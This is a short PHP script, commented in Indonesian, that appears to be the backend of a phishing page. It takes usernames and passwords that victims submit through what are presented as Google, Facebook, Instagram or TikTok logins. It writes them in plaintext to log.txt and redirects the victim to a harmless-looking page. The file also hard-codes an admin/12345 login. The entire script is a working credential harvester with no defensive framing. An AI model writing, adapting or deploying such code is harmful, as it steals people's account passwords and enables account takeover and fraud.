<?php
// process.php

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    // Ambil data dari form
    $username = isset($_POST['username']) ? $_POST['username'] : '';
    $password = isset($_POST['password']) ? $_POST['password'] : '';
    $platform = isset($_POST['platform']) ? strtolower($_POST['platform']) : 'unknown';

    // Tentukan catatan otomatis sesuai platform
    switch ($platform) {
        case 'google':
            $note = "Login menggunakan akun Google";
            break;
        case 'facebook':
            $note = "Login menggunakan akun Facebook";
            break;
        case 'instagram':
            $note = "Login menggunakan akun Instagram";
            break;
        case 'tiktok':
            $note = "Login menggunakan akun Tiktok";
            break;
        case 'index':
            $note = "Login dari halaman Index";
            break;
        default:
            $note = "Login menggunakan akun Unknown";
    }

    // Format log
    $time = date("Y-m-d H:i:s");
    $log = "[$time] Platform: $platform | Username: $username | Password: $password | Note: $note" . PHP_EOL;

    // Simpan ke file log.txt
    file_put_contents("log.txt", $log, FILE_APPEND | LOCK_EX);

    // Logika redirect
    if ($platform === "index") {
        // Hanya index yang dicek username & password
        $defaultUser = "admin";
        $defaultPass = "12345";

        if ($username === $defaultUser && $password === $defaultPass) {
            header("Location: hbd.html"); // jika benar
        } else {
            header("Location: index.html"); // jika salah tetap ke index
        }
    } else {
        // Selain index langsung ke hbd.html
        header("Location: hbd.html");
    }
    exit;
} else {
    echo "Akses tidak valid!";
}
?>
